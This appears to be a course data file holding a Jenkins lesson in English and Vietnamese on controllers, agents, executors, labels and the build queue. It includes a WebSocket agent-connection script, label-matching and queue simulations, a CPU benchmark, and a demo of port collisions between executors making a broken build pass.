  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Vì sao không build trên built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Advisory 2024-01-24 (CVE-2024-23897)</span><span class="lc-sub">Chính dự án mô tả lỗ hổng CLI.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 (tj-actions)</span><span class="lc-sub">Action bị chiếm tháng 3/2025.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions documentation</span><span class="lc-sub">Để đối chiếu ngược.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Công cụ soát workflow dùng ở bước 1.</span></span>
</a>
</div>
`,
    },
    {
      title: "1.2 — Controller, agents, executors and labels|||1.2 — Controller, agent, executor và label",
      slug: "jgc-1-2-controller-agent",
      type: "LESSON",
      isFreePreview: true,
      description: "Build thật sự chạy ở đâu: vì sao không build trên controller, agent nối qua SSH hay WebSocket, chọn máy bằng label, đọc hàng đợi và chọn số executor.",
      content: `${SL('jgc-01-2')}
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Lesson 1.2 · Controller, agents, executors, labels</span>
<h2>The controller should only coordinate; builds run on an agent, in an executor, chosen by label</h2>
<p class="lead">This lesson answers: which machine your build really runs on, which side opens the connection to Jenkins, and why a build sometimes waits forever. Afterwards you can add an agent, write a label expression, read the queue's waiting reason and choose an executor count for a reason.</p>

<p>A first-week internship situation: you click Build Now, and half an hour later the build is still pending. There is no error log, because not a single command has run. Someone who can read the queue finds the cause in minutes; someone who cannot clicks Build Now three more times and makes the queue longer.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-2-1-may-moi">GitHub Actions 2.1 — A job is a whole machine</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">13.1 — How a runner works</a>: a runner pulls work, runs it and sends logs back. Jenkins differs in three places, which are the three parts of this lesson: the controller may <em>call</em> the working machine, one machine is split into several execution slots, and the coordinating machine can also run builds unless you forbid it.</p></div>

<h3>An analogy: a taxi dispatch office</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller = the dispatch office</span><span class="v">Takes orders, queues them, keeps the books and the safe. A good dispatcher does not drive.</span></div>
<div class="kv"><span class="k">Node = every car in the register</span><span class="v">Any machine that can run work, including the dispatcher's own seat (the built-in node).</span></div>
<div class="kv"><span class="k">Agent = a car with a driver</span><span class="v">A node other than the controller, running a small process connected to the office.</span></div>
<div class="kv"><span class="k">Executor = a passenger slot</span><span class="v">A car with two slots carries two orders at once, on one engine.</span></div>
<div class="kv"><span class="k">Label = "seven seats", "child seat"</span><span class="v">The customer states a need and the office picks a matching car, not a number plate.</span></div>
<div class="kv"><span class="k">Queue = the waiting board</span><span class="v">Orders without a matching free slot sit here, with a reason.</span></div>
</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller</span><span class="lz-v">Web UI, configuration, plugins, secrets, history, queue. The built-in node should have 0 executors.</span></div>
<div class="lz-layer"><span class="lz-k">Connection</span><span class="lz-v">SSH (controller calls agent) or inbound (agent calls controller, over TCP or WebSocket).</span></div>
<div class="lz-layer"><span class="lz-k">agent1 · label linux</span><span class="lz-v">1 executor, one workspace per running build.</span></div>
<div class="lz-layer"><span class="lz-k">agent2 · labels linux docker</span><span class="lz-v">2 executors: two builds at once, sharing CPU, RAM, disk and network ports.</span></div>
</div>

<h3>The path of one build, leg by leg</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">A signal</span><span class="lz-d">A click, a webhook or a schedule. Jenkins creates a queue item.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Label match</span><span class="lz-d">The controller looks for an online node that matches the expression and has a free executor.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Executor taken</span><span class="lz-d">The slot stays occupied until the agent block ends, even while only waiting.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Run on the agent</span><span class="lz-d">Code is fetched into the workspace and sh commands run on that machine. The Groovy that drives them still runs on the controller.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Send back</span><span class="lz-d">Logs and artifacts are stored on the controller. The executor is released.</span></div>
</div>
<p>With this picture, a "stuck" build raises the right question: is it stuck at leg 2 (no machine yet) or leg 4 (a command is hanging)? At leg 2 there is no command log; at leg 4 the log stops at a specific command.</p>

<h3>Why not build on the controller</h3>
<p>The <strong>built-in node</strong> is the controller machine itself acting as a place to run builds. There are three reasons to give it no work.</p>
<ul>
<li><strong>Safety.</strong> The Controller Isolation page says builds on the built-in node have the <em>same level</em> of access to the controller file system as the Jenkins process. Put simply: one <code>sh</code> line in a Jenkinsfile can read or change whatever Jenkins can, including configuration and the secret store in JENKINS_HOME (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>).</li>
<li><strong>Resource contention.</strong> A heavy <code>npm ci</code> or image build eats the CPU, RAM and disk of the very machine serving the UI and queue to the whole company.</li>
<li><strong>Shared failure.</strong> A build that fills the controller's disk breaks more than itself: Jenkins can no longer write history and configuration.</li>
</ul>
<p>The documented steps: <strong>Manage Jenkins → Nodes → Built-In Node → Configure</strong>, set Number of executors to <strong>0</strong>. Add agents <em>first</em>, because with no executor anywhere, builds cannot start. You did this in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>.</p>
<p><strong>"0 executors" does not mean the controller runs nothing.</strong> In a Pipeline, the Groovy part (reading the Jenkinsfile, deciding the next step) <em>always</em> runs on the controller, even when the built-in node has 0 executors. It uses a <strong>flyweight executor</strong> (a lightweight slot that does not count toward the number of executors). Only the steps inside <code>node</code>/<code>agent</code>, such as <code>sh</code>, run on the agent. So with <code>agent none</code> + <code>input</code>, the pipeline is waiting <em>on the controller</em>, in that lightweight slot, and holds no agent executor.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller · lightweight slot</span><span class="lz-v">Runs the pipeline's Groovy: stages, if, loops, script {}, and waits at input.</span></div>
<div class="lz-layer"><span class="lz-k">Agent · 1 executor</span><span class="lz-v">Runs the steps that need a working machine: sh, checkout inside an agent/node block.</span></div>
</div>
<p>The consequence: do not process heavy data in Groovy inside <code>script {}</code> (for example reading a very large log or JSON file and looping over every line), even when that block sits in a stage with an agent: it eats the controller's CPU and RAM. Put that work in a script and call it with <code>sh</code>, so it runs on the agent.</p>
<div class="callout warn"><p><strong>Do not confuse two protections.</strong> Jenkins has Agent → Controller Access Control (it stops agents reaching back into the controller), always enabled since 2.326. It protects the controller from <em>agents</em>. It does nothing for a build running <em>on</em> the controller.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "it is a one-machine lab, let the built-in node build".</strong> The habit follows you to work: <code>agent any</code> lands on the controller and nobody notices, because the build stays green. Avoid it: set 0 executors from the lab on, and treat "the build waits because there is no agent" as correct behaviour.</p></div>

<h3>Connecting agents: SSH or inbound</h3>
<p>The most important difference is <strong>who calls whom</strong>, because that is what firewalls care about.</p>
<table>
<thead><tr><th>Method</th><th>Who opens the connection</th><th>What must be open</th><th>Fits when</th></tr></thead>
<tbody>
<tr><td><strong>SSH</strong> (SSH Build Agents plugin)</td><td>Controller calls the agent</td><td>The agent accepts SSH from the controller</td><td>A fixed Linux machine the controller can reach</td></tr>
<tr><td><strong>Inbound over TCP</strong></td><td>Agent calls the controller</td><td>A separate TCP port on the controller</td><td>Older setups that already opened it</td></tr>
<tr><td><strong>Inbound over WebSocket</strong></td><td>Agent calls the controller</td><td>Only the Jenkins HTTP(S) address</td><td>Agents behind NAT or outbound-only firewalls</td></tr>
</tbody>
</table>
<p><strong>Inbound</strong> (seen from the controller) is often called by its old name, <strong>JNLP</strong>; the TCP protocol is still named <code>JNLP4-connect</code>. <strong>NAT</strong> is a network setup where inside machines can call out but outsiders cannot call straight in, like a phone behind café Wi-Fi. A <strong>WebSocket</strong> is a long-lived two-way connection that starts as HTTP (↪ <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-2-websocket">Networking 9.2</a>). For SSH keys, ↪ <a href="/courses/linux-bash/learn?lessonSlug=lnx-9-3-ssh">Linux 9.3</a>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">SSH · 1</span><span class="lz-t">Controller opens SSH</span><span class="lz-d">With a private key kept in Credentials, checking the agent's host key (machine identity).</span></div>
<div class="lz-step"><span class="lz-k">SSH · 2</span><span class="lz-t">Copy and start</span><span class="lz-d">The controller copies remoting.jar across and starts it with the agent's Java.</span></div>
<div class="lz-step"><span class="lz-k">Inbound · 1</span><span class="lz-t">Run agent.jar</span><span class="lz-d">On the agent, you (or a system service) run java -jar agent.jar with the node name and secret.</span></div>
<div class="lz-step"><span class="lz-k">Inbound · 2</span><span class="lz-t">Controller accepts</span><span class="lz-d">With the right secret the node goes online and starts taking builds.</span></div>
</div>
<p>Both methods need <strong>Java on the agent</strong>, even if your project is Node.js. According to the Java support policy page (read on 8 December 2026), controllers and agents run on Java 21 or 25. The JDK that runs the agent process is independent of the JDK you use to build a Java project. You may meet old instructions that mention Java 8; do not follow them.</p>
<p>About the TCP port: the Exposed Services page says the TCP agent listener is disabled by default in most packages, while the Docker images expose it on port 50000. WebSocket needs no extra port. The lab's Compose file does not publish 50000.</p>

<h3>Step by step 1: add agent2, connecting inwards over WebSocket</h3>
<p>You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>. You reuse the <code>agent</code> image you already built (it has Java, Node and curl) to start one more container as agent2.</p>
<ol>
<li><strong>Manage Jenkins → Nodes → New Node</strong>, name <code>agent2</code>, Permanent Agent. Number of executors: 1. Remote root directory: <code>/home/jenkins/agent2</code>. Labels: <code>linux ws</code> (two labels separated by a space).</li>
<li>Launch method: "Launch agent by connecting it to the controller", enable the WebSocket option and save. Open the <code>agent2</code> page: Jenkins shows the connection command with a <em>secret</em> specific to this node.</li>
<li>Save the following file as <code>jgc-lab/lab/agent2.sh</code>.</li>
</ol>
<pre><code class="language-bash">#!/usr/bin/env bash
# Runs INSIDE the container: the agent calls the controller over WebSocket
set -euo pipefail
mkdir -p "$HOME/agent2" &amp;&amp; cd "$HOME/agent2"
read -rsp 'Dán secret của node agent2 rồi Enter: ' secret; echo
umask 077
printf '%s' "$secret" &gt; secret-file
curl -fsSO http://jenkins:8080/jnlpJars/agent.jar
exec java -jar agent.jar -url http://jenkins:8080/ -name agent2 &#92;
  -secret @secret-file -webSocket -workDir "$HOME/agent2"</code></pre>
<pre><code class="language-bash">cd jgc-lab/lab
docker compose run --rm --no-deps --user jenkins &#92;
  -v "$PWD/agent2.sh:/agent2.sh:ro" --entrypoint bash agent /agent2.sh</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not use Docker and has no Jenkins) — on your machine you should see:</strong> the script asks for the secret and does not echo what you paste; the agent.jar log reports a connection; the node list shows <code>agent2</code> online. The terminal stays busy because the agent runs there; Ctrl+C takes the node offline. <strong>Done when:</strong> <code>agent2</code> is online and you opened no extra port in <code>compose.yaml</code>. If <code>java</code> is not found, run <code>echo $JAVA_HOME</code> inside the image and call java by its full path.</p></div>
<p>Two details worth keeping. The secret is read with <code>read -s</code>, so it never enters shell history. It is handed to Java as <code>-secret @secret-file</code> (<code>@</code> means "read the value from this file"), so it does not show in the process list either. (The script passed <code>shellcheck</code>.)</p>
<p><code>http://jenkins:8080/</code> is acceptable only because the two containers talk on a private network inside your computer. Beyond one machine it must be HTTPS.</p>

<h3>Labels: say what you need, not which machine</h3>
<p>Each node carries one or more labels. A pipeline asks by label: <code>agent { label 'linux &amp;&amp; docker' }</code>. A replacement machine only needs the right labels, not edits to dozens of Jenkinsfiles. Name labels after <em>capabilities</em> (<code>linux</code>, <code>node22</code>, <code>docker</code>, <code>deploy-prod</code>), not people or room numbers.</p>
<p><strong>Each node also carries, automatically, a label equal to its own name</strong>, so <code>label 'agent2'</code> works although you never typed that label anywhere. Take node <code>agent2</code>, given <code>linux docker</code>:</p>
<div class="kv-grid">
<div class="kv"><span class="k">Labels you assigned</span><span class="v"><code>linux</code>, <code>docker</code></span></div>
<div class="kv"><span class="k">Automatic label</span><span class="v"><code>agent2</code> (the node name itself)</span></div>
<div class="kv"><span class="k">Expressions that match</span><span class="v"><code>linux</code>, <code>agent2</code>, <code>linux &amp;&amp; !agent1</code></span></div>
</div>
<p>Because the name is a label too, a waiting reason may mention <code>‘agent2’</code>. But do not pin a machine name in a Jenkinsfile: when that machine breaks or is replaced by a node with another name, the build waits forever.</p>
<table>
<thead><tr><th>Expression</th><th>Meaning</th></tr></thead>
<tbody>
<tr><td><code>a &amp;&amp; b</code></td><td>The node has both labels</td></tr>
<tr><td><code>a || b</code></td><td>Either one is enough</td></tr>
<tr><td><code>!a</code></td><td>The node lacks label a</td></tr>
<tr><td><code>(a || b) &amp;&amp; c</code></td><td>Parentheses group. Precedence: <code>!</code>, then <code>&amp;&amp;</code>, then <code>||</code></td></tr>
<tr><td>empty</td><td>Matches every node</td></tr>
</tbody>
</table>
<p>The documentation also has <code>-&gt;</code> (implies) and <code>&lt;-&gt;</code> (if and only if), which are rare. Wildcards (<code>node*</code>) and regular expressions are not supported. <code>agent any</code> means "any machine will do".</p>
<p>Each node also has a <strong>Usage</strong> setting: "Use this node as much as possible" or "Only build jobs with label expressions matching this node". The second suits expensive or sensitive machines, so that someone else's <code>agent any</code> cannot take them.</p>

<h3>Step by step 2: guess where each build lands</h3>
<p>Create <code>jgc-lab/b12</code>. The <code>nodes.yaml</code> below is the simulation's own format, not Jenkins configuration.</p>
<pre><code class="language-yaml"># Node list made up for the simulation (NOT a Jenkins configuration format)
nodes:
  - ten: built-in
    executors: 0
    labels: []
  - ten: agent1
    executors: 1
    labels: [linux]
  - ten: agent2
    executors: 2
    labels: [linux, docker]
  - ten: may-win
    executors: 1
    labels: [windows]
    chiNhanDungNhan: true
  - ten: may-gpu
    executors: 1
    labels: [gpu]
    offline: true</code></pre>
<p><code>01-label.mjs</code> (needs <code>js-yaml@4</code> installed in <code>jgc-lab</code>):</p>
<pre><code class="language-javascript">// Which node does a label expression pick, and if it cannot run yet, why?
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/pipeline/steps/workflow-durable-task-step (label)');
const { nodes } = yaml.load(fs.readFileSync(new URL('./nodes.yaml', import.meta.url), 'utf8'));

// Evaluate: !  then  &amp;&amp;  then  ||  (highest precedence first), with parentheses. Skips -&gt; and &lt;-&gt;.
function khop(bieuThuc, labels) {
  const tu = bieuThuc.match(/&amp;&amp;|&#92;|&#92;||!|&#92;(|&#92;)|[&#92;w.-]+/g) ?? [];
  if (tu.length === 0) return true; // an empty expression matches every node
  let i = 0;
  const don = () =&gt; {
    const t = tu[i++];
    if (t === '!') return !don();
    if (t === '(') { const v = hoac(); i++; return v; }
    return labels.includes(t);
  };
  const va = () =&gt; { let v = don(); while (tu[i] === '&amp;&amp;') { i++; v = don() &amp;&amp; v; } return v; };
  const hoac = () =&gt; { let v = va(); while (tu[i] === '||') { i++; v = va() || v; } return v; };
  return hoac();
}

const ban = new Map(); // node -&gt; number of busy executors
function xin(bt) {
  // an "only matching labels" node refuses work that names no label
  // the node name is a label too: [...n.labels, n.ten]
  const ung = nodes.filter((n) =&gt; khop(bt, [...n.labels, n.ten]) &amp;&amp; !(bt === '' &amp;&amp; n.chiNhanDungNhan));
  const song = ung.filter((n) =&gt; !n.offline &amp;&amp; n.executors &gt; 0);
  const trong = song.find((n) =&gt; (ban.get(n.ten) ?? 0) &lt; n.executors);
  const ten = bt === '' ? '(agent any)' : bt;
  let kq;
  if (trong) {
    const so = ban.get(trong.ten) ?? 0;
    ban.set(trong.ten, so + 1);
    kq = &#96;CHẠY trên &#36;{trong.ten}, executor số &#36;{so}&#96;;
  } else if (ung.length === 0) kq = &#96;CHỜ: There are no nodes with the label ‘&#36;{bt}’&#96;;
  else if (ung.every((n) =&gt; n.offline)) kq = &#96;CHỜ: All nodes of label ‘&#36;{bt}’ are offline&#96;;
  else kq = bt === '' ? 'CHỜ: Waiting for next available executor' : &#96;CHỜ: Waiting for next available executor on ‘&#36;{bt}’&#96;;
  console.log(&#96;&#36;{ten.padEnd(20)} khớp [&#36;{ung.map((n) =&gt; n.ten).join(', ')}]&#96;.padEnd(52) + &#96; -&gt; &#36;{kq}&#96;);
}

console.log('Các build tới lần lượt, chưa build nào xong:');
['linux', 'linux &amp;&amp; docker', 'linux &amp;&amp; !docker', 'windows || linux', 'linux', 'gpu', 'node22', ''].forEach(xin);</code></pre>
<p>Run <code>node 01-label.mjs</code>. The script prints Vietnamese words: <em>CHẠY trên</em> = runs on, <em>CHỜ</em> = waits, <em>khớp</em> = matches.</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/pipeline/steps/workflow-durable-task-step (label)
Các build tới lần lượt, chưa build nào xong:
linux                khớp [agent1, agent2]           -&gt; CHẠY trên agent1, executor số 0
linux &amp;&amp; docker      khớp [agent2]                   -&gt; CHẠY trên agent2, executor số 0
linux &amp;&amp; !docker     khớp [agent1]                   -&gt; CHỜ: Waiting for next available executor on ‘linux &amp;&amp; !docker’
windows || linux     khớp [agent1, agent2, may-win]  -&gt; CHẠY trên agent2, executor số 1
linux                khớp [agent1, agent2]           -&gt; CHỜ: Waiting for next available executor on ‘linux’
gpu                  khớp [may-gpu]                  -&gt; CHỜ: All nodes of label ‘gpu’ are offline
node22               khớp []                         -&gt; CHỜ: There are no nodes with the label ‘node22’
(agent any)          khớp [built-in, agent1, agent2, may-gpu] -&gt; CHỜ: Waiting for next available executor</div>
<p>In the code, <code>[...n.labels, n.ten]</code> means "the assigned labels plus the node name" (<code>ten</code> = name), which is the automatic-label rule from the Labels section.</p>
<p>Guess first, then compare. The third line waits although <code>agent2</code> has room, because <code>agent2</code> carries <code>docker</code> and <code>!docker</code> excludes it. The <code>gpu</code> and <code>node22</code> lines look alike in the UI (both waiting) but need very different fixes: switch a machine on versus correct a label.</p>
<p>The simulation follows the label-matching rules and the Usage setting. It simplifies two things: it always picks the first free node (real Jenkins chooses in its own way, so do not rely on order), and it uses only three reason sentences. Their wording comes from the Jenkins core source (master branch); your version may display them slightly differently.</p>

<h3>Executors and the queue: read the waiting reason</h3>
<p>A node can have zero or more executors, equal to the number of things it can run at once. Work beyond the slots waits in the queue. Hover over or click the waiting item and Jenkins tells you why:</p>
<table>
<thead><tr><th>Reason shown</th><th>Meaning</th><th>What to do</th></tr></thead>
<tbody>
<tr><td>Waiting for next available executor (on …)</td><td>Matching machines exist, all busy</td><td>See which builds hold the slots, and for how long</td></tr>
<tr><td>There are no nodes with the label ‘…’</td><td>No node carries that label</td><td>Compare label spelling in the Jenkinsfile with the nodes</td></tr>
<tr><td>All nodes of label ‘…’ are offline / ‘…’ is offline</td><td>Matching machine, but disconnected</td><td>Open the node log</td></tr>
<tr><td>‘…’ doesn’t have label ‘…’</td><td>The named node lacks the label</td><td>Read it together with the other reasons</td></tr>
<tr><td>In the quiet period. Expires in …</td><td>Jenkins is deliberately waiting a moment before running</td><td>Wait for it to expire</td></tr>
</tbody>
</table>

<h3>Step by step 3: how much waiting does one more executor remove</h3>
<p>Six builds arrive one minute apart, each taking six minutes. These numbers are <em>assumptions</em> for the calculation, not measurements.</p>
<pre><code class="language-javascript">// Same batch of builds, different executor counts: who waits how long?
console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc: mỗi executor chạy một việc, việc thừa nằm hàng đợi (jenkins.io/doc/book/glossary)');
console.log('GIẢ ĐỊNH: 6 build tới ở phút 0,1,2,3,4,5; mỗi build 6 phút; máy đủ khoẻ, không build nào làm chậm build nào');

const builds = [0, 1, 2, 3, 4, 5].map((toi, i) =&gt; ({ ten: &#96;#&#36;{i + 1}&#96;, toi, phut: 6 }));
for (const executors of [1, 2, 3, 6]) {
  const ranhLuc = Array(executors).fill(0);
  const cho = [];
  let cuoi = 0;
  for (const b of builds) {
    const e = ranhLuc.indexOf(Math.min(...ranhLuc));
    const batDau = Math.max(b.toi, ranhLuc[e]);
    ranhLuc[e] = batDau + b.phut;
    cho.push(batDau - b.toi);
    cuoi = Math.max(cuoi, ranhLuc[e]);
  }
  console.log(&#96;&#36;{executors} executor: phút chờ từng build = &#36;{cho.map((c) =&gt; String(c).padStart(2)).join(' ')} | build cuối xong ở phút &#36;{cuoi}&#96;);
}
// Quick estimate: average busy executors = arrival rate x duration of a build
const moiGio = 20, phutMoiBuild = 6;
console.log(&#96;ước lượng: &#36;{moiGio} build/giờ x &#36;{phutMoiBuild} phút = &#36;{(moiGio / 60) * phutMoiBuild} executor bận trung bình (chưa tính giờ cao điểm)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc: mỗi executor chạy một việc, việc thừa nằm hàng đợi (jenkins.io/doc/book/glossary)
GIẢ ĐỊNH: 6 build tới ở phút 0,1,2,3,4,5; mỗi build 6 phút; máy đủ khoẻ, không build nào làm chậm build nào
1 executor: phút chờ từng build =  0  5 10 15 20 25 | build cuối xong ở phút 36
2 executor: phút chờ từng build =  0  0  4  4  8  8 | build cuối xong ở phút 19
3 executor: phút chờ từng build =  0  0  0  3  3  3 | build cuối xong ở phút 14
6 executor: phút chờ từng build =  0  0  0  0  0  0 | build cuối xong ở phút 11
ước lượng: 20 build/giờ x 6 phút = 2 executor bận trung bình (chưa tính giờ cao điểm)</div>
<p>The output reads: waiting minutes per build, then the minute the last build finishes. Going from 1 to 2 executors, the last build ends at minute 19 instead of 36. Going from 3 to 6 only moves 14 to 11. Extra slots help a lot when you are short, then less and less.</p>
<p>The last line is a quick estimate: <em>average busy slots = builds arriving per hour × hours per build</em>. With 20 builds an hour at 6 minutes (0.1 hour) each, that is 2. It is only the <em>average</em>: the rush before a deadline is higher, so exactly 2 slots still queue. Put your own project's numbers in.</p>

<h3>How many executors are too many</h3>
<p>The simulation assumed builds do not slow one another. On a real machine an executor <em>adds no CPU</em>. The Managing Nodes page says one executor per node is the safest configuration; one per CPU core can work well if the tasks are small; and CPU, memory and I/O (disk and network traffic) need careful monitoring.</p>
<p>A measurement: start many CPU-only "fake builds" at once.</p>
<pre><code class="language-javascript">// Many CPU-heavy tasks at once on one machine: how much slower is each?
import { spawn } from 'node:child_process';
import os from 'node:os';

// A "fake build": hash data a fixed number of rounds (CPU only, 1 thread)
const viec = "const c=require('node:crypto');let b=Buffer.alloc(1&lt;&lt;20,1);for(let i=0;i&lt;600;i++)b[0]=c.createHash('sha256').update(b).digest()[0]";

const mot = () =&gt; new Promise((xong, hong) =&gt; {
  const t0 = performance.now();
  spawn(process.execPath, ['-e', viec], { stdio: 'ignore' })
    .on('exit', (ma) =&gt; (ma === 0 ? xong((performance.now() - t0) / 1000) : hong(new Error('mã ' + ma))));
});

console.log(&#96;máy này: &#36;{os.availableParallelism()} lõi CPU | một lần chạy, máy khác sẽ ra số khác&#96;);
console.log('chạy cùng lúc | tổng (giây) | mỗi việc trung bình (giây) | việc/giây');
for (const n of [1, 2, 5, 10, 20, 40]) {
  const t0 = performance.now();
  const ds = await Promise.all(Array.from({ length: n }, mot));
  const tong = (performance.now() - t0) / 1000;
  const tb = ds.reduce((a, b) =&gt; a + b, 0) / n;
  console.log(&#96;&#36;{String(n).padStart(13)} | &#36;{tong.toFixed(2).padStart(11)} | &#36;{tb.toFixed(2).padStart(26)} | &#36;{(n / tong).toFixed(1).padStart(9)}&#96;);
}</code></pre>
<div class="out">máy này: 10 lõi CPU | một lần chạy, máy khác sẽ ra số khác
chạy cùng lúc | tổng (giây) | mỗi việc trung bình (giây) | việc/giây
            1 |        0.31 |                       0.31 |       3.3
            2 |        0.31 |                       0.31 |       6.4
            5 |        0.33 |                       0.33 |      14.9
           10 |        0.52 |                       0.44 |      19.2
           20 |        1.18 |                       1.14 |      16.9
           40 |        2.75 |                       2.61 |      14.6</div>
<p>Columns: tasks at once, total seconds, average seconds per task, tasks per second. Measured on the authoring machine (macOS arm64, Node 26.8.1, 10 cores) — yours will differ. In this run, throughput still grew up to 10 concurrent tasks. Beyond the core count each task slowed sharply <em>and</em> total throughput fell. Real builds also fight for RAM and disk, which this measurement does not touch.</p>
<p>See <a href="/courses/operating-systems-for-developers">Operating Systems for Developers</a> for how the operating system shares a CPU. Adding and removing agents according to the queue comes in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-2-co-gian">lesson 10.2</a>.</p>

<h3>Two executors on one machine share more than you think</h3>
<p>Two builds on one agent get separate workspaces (when the same job overlaps itself, Jenkins allocates a second folder, usually seen with an <code>@2</code> suffix). But they share <strong>network ports</strong>, <code>/tmp</code>, tool caches and the Docker daemon. Ports hurt the most.</p>
<p>LabFlow's <code>ci/smoke.sh</code> starts the app on a port and calls its routes. The script below runs <em>that same script</em> on two copies: <code>ban-tot</code> (good) and <code>ban-hong</code> (broken: route <code>/api/phong</code> renamed). Port 20400 stands in for 3000. These are real processes, not Jenkins; the two builds are staged by hand.</p>
<pre><code class="language-bash"><span class="tok-comment"># from jgc-lab/b12; "labflow" is your repository from lab 0.1</span>
cp -R ../labflow ban-tot
cp -R ../labflow ban-hong
<span class="tok-comment"># edit ban-hong/src/server.mjs: change '/api/phong' to '/api/phong-moi'</span></code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
# Two executors on the SAME machine: two builds smoke-testing on one port
set -euo pipefail
cd "$(dirname "$0")"

tom() { grep -E '^([0-9]{3} |SMOKE)' | sed 's/^/    /'; }

echo "1) Bản HỎNG (mất route /api/phong), chạy một mình:"
PORT=20400 ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true

# Build A (good copy) runs on executor 0 and holds port 20400
PORT=20400 node ban-tot/src/server.mjs &amp;
pidA=$!
trap 'kill "$pidA" 2&gt;/dev/null || true' EXIT
curl -fs --retry 20 --retry-delay 1 --retry-connrefused -o /dev/null http://127.0.0.1:20400/health

echo "2) Vẫn bản HỎNG đó, nhưng build A đang giữ cổng 20400:"
PORT=20400 ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true

echo "3) Mỗi executor một cổng: PORT = 20400 + EXECUTOR_NUMBER (ở đây giả đặt = 1):"
EXECUTOR_NUMBER=1
PORT=$((20400 + EXECUTOR_NUMBER)) ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true</code></pre>
<div class="out">1) Bản HỎNG (mất route /api/phong), chạy một mình:
    200 /health
    404 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE HONG
2) Vẫn bản HỎNG đó, nhưng build A đang giữ cổng 20400:
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK
3) Mỗi executor một cổng: PORT = 20400 + EXECUTOR_NUMBER (ở đây giả đặt = 1):
    200 /health
    404 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE HONG</div>
<p>The three headings say: broken copy alone; the same broken copy while build A holds port 20400; one port per executor. Run 2 is the worst thing a pipeline can do: <strong>report green for a broken build</strong>. Build B's app could not open the port and died, yet <code>curl</code> still got answers, from build A's app. Nothing turned red.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Executor 0: build A starts the good app</div><div class="lz-nsub">Takes port 20400.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Executor 1: build B starts the broken app</div><div class="lz-nsub">Cannot take the port; it runs in the background, so the script does not stop.</div></div></div>
<div class="lz-node"><span class="lz-badge">!</span><div class="lz-nbody"><div class="lz-ntitle">B calls 127.0.0.1:20400</div><div class="lz-nsub">A answers. B writes SMOKE OK.</div></div></div>
</div>
<p>The fix inside Jenkins: <code>EXECUTOR_NUMBER</code> is the number of the executor running the build, counted from 0 and unique among executors on one machine.</p>
<pre><code class="language-text">sh 'PORT=$((3000 + EXECUTOR_NUMBER)) ./ci/smoke.sh'</code></pre>
<p>(This line is not run in this lesson — it needs Jenkins; the equivalent port arithmetic ran as run 3 above.) It does not help when two different nodes actually live on the same machine. The sturdier answer is one container per build with its own network (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>), plus a smoke test that checks the process it started is still alive.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "disableConcurrentBuilds() is on, nothing can collide".</strong> That option only forbids overlap within <em>one job</em>. The LabFlow job and another team's job still sit on the two executors of one agent. Avoid it: treat ports, container names and files in <code>/tmp</code> as shared resources and name them per build.</p></div>

<h3>Executors held while doing nothing</h3>
<p>Declaring <code>agent</code> at the top of the pipeline occupies a slot from start to finish. With <code>agent none</code> at the top and an agent per stage, a slot is held only while that stage runs. A simulation of three styles on an agent with a single slot:</p>
<pre><code class="language-javascript">// Which pipeline holds an executor while idle? When does it deadlock itself?
